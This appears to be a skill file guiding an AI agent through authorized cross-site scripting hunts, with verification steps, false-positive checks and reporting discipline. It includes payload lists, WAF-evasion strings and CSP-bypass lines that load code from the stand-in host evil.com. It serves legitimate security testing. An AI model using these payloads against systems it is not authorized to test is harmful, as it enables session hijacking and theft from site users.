---
name: hunt-xss
description: XSS — reflected, stored, DOM, postMessage, WAF bypass, CSP bypass. Must demonstrate script execution in victim's context.
---

# XSS HUNTING — 3 BULLETS MAX

**Core:** Malicious script EXECUTES in victim's browser with their session.

## DIFFERENTIAL
```bash
# Normal input → safe
curl -s "https://target.com/search?q=hello" | grep "hello"
# Payload → unescaped = XSS
curl -s "https://target.com/search?q=<script>alert(1)</script>" | grep "<script>"
```

## PAYLOADS (by context)
```
HTML context:    <script>alert(1)</script>  <img src=x onerror=alert(1)>
Attribute:      " onfocus=alert(1) autofocus="  ' onmouseover=alert(1)'
JS context:      '-alert(1)-'  \-alert(1)//
URL context:     javascript:alert(1)
DOM sources:     location.hash, document.referrer, window.name
DOM sinks:       innerHTML, document.write, eval, setTimeout(string)
```

## WAF BYPASS
```
Case: <ScRiPt>  Comment: <scr/**/ipt>  Encoding: &#x3C;script&#x3E;
Double: %253Cscript%253E  SVG: <svg/onload=alert(1)>
Details: <details open ontoggle=alert(1)>
Input: <input onfocus=alert(1) autofocus>
Polyglot: '"><marquee><img src=x onerror=confirm(1)></marquee>
```

## CSP BYPASS
```
JSONP: <script src="https://target.com/jsonp?callback=alert(1)//"></script>
Angular: <script src="angular.min.js"></script><div ng-app>{{constructor.constructor('alert(1)')()}}</div>
Base: <base href="https://evil.com/">  Font: @font-face{src:url('https://evil.com/font')}
Service Worker: navigator.serviceWorker.register('https://evil.com/sw.js')
```

## COMPOUND RISK (note it, don't stage it)
```
Reflected XSS + cookie theft      → note: session impact depends on cookie flags
Stored XSS + admin views content  → note: would reach privileged users
DOM XSS + OAuth flow              → note: token exposure depends on flow
Self-XSS + CSRF                   → note: needs a delivery vector to matter
```

Report the XSS you proved, at the severity its **actual** impact supports.
Check the cookie flags (`HttpOnly` is the norm) and say what is reachable;
do not attempt to ride an admin session or exfiltrate a real token to make the
report look bigger. If cookie theft is genuinely possible, one demonstration
against your own test account is the whole proof.

## FALSE POSITIVES
- Payload HTML-encoded (`&lt;`) → not XSS
- In JS string (needs different escape) → not XSS
- Self-XSS only → **not reportable** (Gate 6); do not try to weaponize delivery
- CSP blocks execution → not XSS (report the CSP gap separately, if at all)

## CANDIDATE vs CONFIRMED — THE VERIFICATION GATE

A payload that lands in a response or a stored field is a CANDIDATE,
nothing more. It becomes a CONFIRMED finding only with browser
execution evidence: render the page (or the stored-content view) in
a real browser and observe the payload run — a dialog, a DOM marker
you planted, or a callback to your listener. Rules that follow:

- Never label an API-only observation "confirmed XSS". Record it as
  a candidate with the exact sink and context, and name the browser
  step that is still owed.
- Never submit your own payload pre-encoded (`&lt;svg onload=…&gt;`)
  as the test. If the value you sent was already encoded by you, the
  response proves nothing about the application's encoding — resend
  the raw payload and let the application show its hand.
- If the application sanitises the payload (stored value comes back
  stripped or emptied), that is a recorded NEGATIVE for that sink —
  seal it and move to the next context instead of re-firing variants
  at a sink that has already answered.

## THE EXECUTION VERIFICATION LADDER

The gate above says what "confirmed" costs. This is how you pay it,
rung by rung — a candidate climbs only by producing the next rung's
evidence, and the rung it stopped at is what the report says:

1. **Marker in place.** Your unique marker (`xssverify7f3` — unique
   per sink, never `alert(1)` at this stage) lands in the page or
   stored view, in a recorded context (body / attribute / JS string).
   Reflection alone ends here: candidate.
2. **Breakout shaped.** A payload built for that exact context
   reaches the response unencoded — raw `<`, quotes and handler
   intact, confirmed by diffing what you sent against what came
   back. Still a candidate: unencoded is not executed.
3. **Execution observed.** Render the page (or the victim view of
   the stored content) in a real browser. Proof is one of: your DOM
   marker node exists in the rendered DOM, a canary callback fires
   at your listener carrying the per-sink token, or a dialog is
   captured. Screenshot or DOM dump attached to the ledger entry.
   **This rung is the confirmation.** Nothing below it is.
4. **Victim context.** The same render under a *different* account
   (or anonymous, if the surface allows) — this is what separates a
   finding from self-XSS. For stored payloads, the second account's
   ordinary view of the content is the test, not a crafted link.
5. **Policy in force.** The execution from rung 3 happened with the
   target's real CSP served — re-check the header on the proving
   response. Execution with the policy stripped, absent, or on a
   different host proves a different, lesser claim; say which.

When no browser is available in the environment, the finding stops
at rung 2 and the ledger entry names rung 3 as the owed step. Do
not promote on confidence, payload reputation, or a scanner's say-so.

## THE REAL-FRONTEND PATH — DOM CHALLENGES LIVE IN THE BROWSER

When the target ships a real frontend (an SPA served to browsers,
not an API stub), a whole class of XSS is *unreachable from curl*:
the source never crosses the wire. `location.hash` is not sent to
the server, client routers parse it in-page, and the sink fires
only when the application's own JavaScript runs. API-only testing
of these surfaces produces candidates at best and false negatives
at worst. Drive the actual UI with the browser tool:

1. **Load the real app first.** Open the target's frontend, let the
   SPA boot, and map its client routes from the shipped JS (route
   table, lazy chunks) — the route that reads `location.hash`,
   `location.search`, or `window.name` is the surface; the API
   endpoint behind it usually is not.
2. **Deliver through the fragment.** Craft the URL the way a victim
   would receive it: `https://target/#/route/<payload>` (or the
   app's actual hash-routing shape). The payload rides the fragment,
   so no server log will ever show it — if your only evidence is a
   request log, you have not tested this class.
3. **Trigger the render.** Navigate the route in the browser,
   perform the UI action that makes the app read the source (route
   change, search submit, tab switch), and wait for the client code
   to process it. A payload that fires only after a specific
   in-page action is still a finding — record the action.
4. **Verify in page context.** Execution proof is the verification
   ladder's rung 3, observed from inside the page: your DOM marker
   node present in the rendered DOM, or your canary callback fired.
   Use the browser tool's evaluate to inspect the DOM state — and
   read the error tag before retrying a failed evaluate: a
   `syntax` tag means *your script* is malformed (fix the script),
   a `bridge` tag means the transport mangled it (change the
   script's shape — leading comment, trailing line comment, regex
   first character — or split it). Retrying the identical script
   against a bridge error is a wasted cycle.
5. **Use the app's own verification hooks when they exist.** Some
   apps (training targets especially) expose a challenge/verify
   mechanism — a socket event, a verify endpoint, a scoreboard
   callback — that confirms client-side execution server-side.
   Fire it only *after* the in-browser execution from step 4; the
   hook confirms the proof, it is not a substitute for it, and
   calling it with an unexecuted payload teaches you nothing.
6. **Record the owed rung honestly.** If the environment has no
   working browser path, DOM candidates stop at ladder rung 2 with
   rung 3 named as owed — the same discipline as the gate above.
   "The API reflected it" is never a DOM-XSS conclusion.

## CONTEXT INVENTORY — FIND THE SINK BEFORE THE PAYLOAD

XSS hunting fails when you spray payloads before you know where input lands.
Inventory first: for every parameter, header, cookie, filename, and stored
field, record (a) where it reflects or persists, and (b) the exact context.

```
Contexts and what breaks out of them:
HTML body        → tag injection, event handlers
Quoted attribute → quote close + event handler (href/src are special: scheme)
Unquoted attr    → space or / + event handler
JS string        → quote close, </script> close, template literal ${}
JS code block    → operator/statement injection, comment close
URL parameter    → javascript:/data: only if it lands in href/src/action
JSON in <script> → </script> breakout; escaped \/ or \u003c is the tell
CSS context      → expression() is dead; url()/import seams only
```

Sources for DOM XSS — grep the shipped JS, don't guess:

```
Sources: location.* (href/search/hash), document.URL/referrer,
         window.name, postMessage events, localStorage/sessionStorage,
         URLSearchParams, cookie values read by JS
Sinks:   innerHTML/outerHTML, insertAdjacentHTML, document.write/writeln,
         eval, Function, setTimeout/setInterval(string), jQuery .html()/
         .append()/$(), location assignment, srcdoc, DOMParser into live DOM
```

Workflow: pick one source, trace it through minified code with a unique
marker string (`xsstrace7f3`), confirm it reaches a sink unsanitised, then
build the smallest payload for that context. A marker that lands encoded in
HTML but raw in a JS string is two different findings with two different
payloads — test each landing spot separately.

## FRAMEWORK AUTO-ESCAPE SEAMS

React, Vue, Angular escape by default. The bugs live in the explicit opt-outs:

```
React:   dangerouslySetInnerHTML, href={userInput} (javascript: passes),
         ref-based DOM writes, markdown renderers without sanitisation
Vue:     v-html, :href bindings, template compilation from user strings,
         Vue.compile / runtime-only template from DOM
Angular: bypassSecurityTrustHtml/Url/ResourceUrl, [innerHTML],
         template injection when server renders user strings as templates
Server:  markdown → HTML (link/image URLs, raw HTML passthrough),
         template engines with autoescape off per-variable (|safe, {{{ }}}),
         PDF/email generators rendering the same stored HTML
```

Framework version matters: older AngularJS in the page means client-side
template injection — `{{constructor.constructor('alert(1)')()}}` in a reflected
field is a sandbox escape, not a curiosity. Check for mixed stacks: a modern
SPA embedding one legacy widget is the classic seam.

## STORED-VIA-FILE AND PREVIEW SURFACES

Stored XSS hides where content is *processed*, not typed:

```
- SVG uploads (script inside SVG executes when served as image/svg+xml
  from the app origin — same-origin serving is the bug, the SVG is the vector)
- Markdown/image alt text, filenames reflected in galleries and admin queues
- CSV/Excel imports rendered in dashboards (formula injection is separate;
  HTML in imported cells rendered raw is XSS)
- Profile fields consumed by OTHER apps: mobile WebViews, admin panels,
  support tooling, email clients — test where it's read, not where it's written
- Rich-text editors, comment previews, oEmbed/link unfurlers, PDF previews
- Error pages and logs viewed in internal dashboards (User-Agent, Referer,
  404 paths) — blind XSS territory; use a canary callback on YOUR infra
  (the built-in `oob` listener works when the rendering host can reach it)
```

## CSP EVALUATION AND BYPASS STRATEGY

Read the policy before fighting it. Fetch headers, note every directive:

```
1. No CSP / unsafe-inline in script-src → policy is decoration; say so.
2. script-src with a host allowlist → look for JSONP endpoints, Angular/
   jQuery hosted there, open file upload on an allowed host, or any
   user-controllable .js path on an allowed origin.
3. nonce-based → does the nonce leak (cached pages, dangling markup
   injection into an existing script block, nonce reused across responses)?
   Is there a strict-dynamic gap via script gadgets in the page's own JS?
4. object-src/base-uri missing → <base> hijack and plugin vectors remain
   even when script-src is tight; report as hardening, not as XSS.
5. Report-Only header → it blocks nothing. Note it and move on.
```

CSP bypass claims need the same proof standard: the payload must execute
*with the real policy in force*, in a browser, not with the header stripped.

## MUTATION XSS AND DOM CLOBBERING

mXSS: payload is inert at parse time but mutates when the browser
re-serialises it — typically inside `innerHTML` round-trips, sanitizer
output re-parsed in a different namespace (SVG/MathML integration points),
or rich-text editors that parse → serialise → re-insert. Test by placing
the candidate in the actual editor/sanitizer flow and inspecting the DOM
*after* the round-trip, not the raw response.

DOM clobbering: attacker-controlled `id`/`name` attributes overwrite
expected globals (`window.x`, `document.forms`, config objects). Look for
JS that reads `window.<name>` or element globals without declaring them,
then inject markup (through any HTML injection, even a "safe" one that
strips script) defining that name. Impact is logic corruption — undefined
checks pass, URLs/config get attacker values — prove the variable read,
not just the injection.

## PROOF DISCIPLINE AND IMPACT ESCALATION

- Self-XSS is not a finding. If execution requires the victim to paste
  into their own console or visit a payload only they can create, stop.
- A stored payload that fires only in your own account view is self-XSS
  until you show another role (or an unauthenticated view) rendering it.
- Escalation that counts: payload fires in an admin/moderation queue →
  demonstrate on a test admin account you control; CSRF token readable
  from DOM → show the token node is reachable, don't perform the action;
  HttpOnly set → pivot the claim: DOM access, actions-as-victim, and
  token-in-DOM theft are still real impact; say which one you proved.
- Session riding via XSS is an impact *statement*, not a licence: one
  benign action-as-victim on your own second account is the ceiling.

## FALSE-POSITIVE TRAPS

- Reflection inside a JSON response with `application/json` and no HTML
  sniffing path → not XSS until a browser renders it as HTML.
- Payload executes only with a header/cookie the victim cannot be made
  to send → delivery problem; downgrade or drop.
- Sanitizer strips your test string but a *different* context (attribute
  vs body) was never tested → inconclusive, not negative.
- Framework escapes in the SPA but the same field is rendered raw in the
  PDF/email/admin export → that's the finding; test every consumer.

## REPORTING CHECKLIST

- [ ] Type (reflected/stored/DOM/mXSS) and exact source → sink path
- [ ] Context (HTML/attr/JS/URL) and the minimal working payload
- [ ] Browser proof: screenshot/recording of execution in victim context
- [ ] Who is affected: roles that render it, authentication required
- [ ] CSP in force during proof, and how the payload coexists with it
- [ ] Cookie flags checked; impact claimed = impact actually demonstrated
- [ ] Self-XSS excluded explicitly (another account/role renders it)
- [ ] Affected consumers listed (web, admin, mobile WebView, email, PDF)

## ATTEMPT GUARANTEE — STORED XSS IS A TWO-STEP TEST

The classic miss: the payload is reflected somewhere, the hunt moves
on, and the stored sink is never exercised — or the payload is never
submitted through the real create flow at all. A stored-XSS surface
is recordable as tested only when BOTH steps are in the evidence:

```
[ ] SUBMIT: the payload is stored through the real user flow (post
    the comment, save the profile, upload the file, set the name) —
    with the account and object that will render it identified
[ ] READ: the sink is then rendered or read in its consuming context
    (the public page, the admin/moderation view, the email, the PDF)
    and the execution — or the exact sanitised output — is captured
```
Reflection in the submission response is step zero, not the test.
If the sink cannot be reached (no rendering role available), the
surface is recorded as UNTESTED-sink, with the stored payload and
the missing consumer named — never as "no XSS".

## SINK INVENTORY BEFORE PAYLOADS — AND STOP RE-FIRING SOLVED SINKS

Measured zero on one bench was scheduling: the family was never
reached. On the other, reflected search XSS solved early and later
probes re-fired the same sink while stored/DOM rows stayed untried.
Discipline:

- Inventory sinks first: every reflected parameter, every stored
  field and *where it is later rendered* (profile, review, admin
  list, email, export), DOM sources/sinks in shipped JS, and
  postMessage handlers. Each sink is its own ledger row.
- A solved sink is closed (plateau rule): move to the next sink
  class — reflected → stored → DOM → postMessage — before variant
  payloads on a sink that already answered either way.
- Stored tests are two requests minimum: plant with identity A,
  render with identity B (or the admin/consumer view). Planting
  without viewing is not a test; viewing your own plant in your own
  session proves at most self-XSS.
- One context probe per sink first (unique marker, observe encoding
  context), then the payload family for that context. Marker absent
  or fully encoded = recorded negative for that sink; rotate.
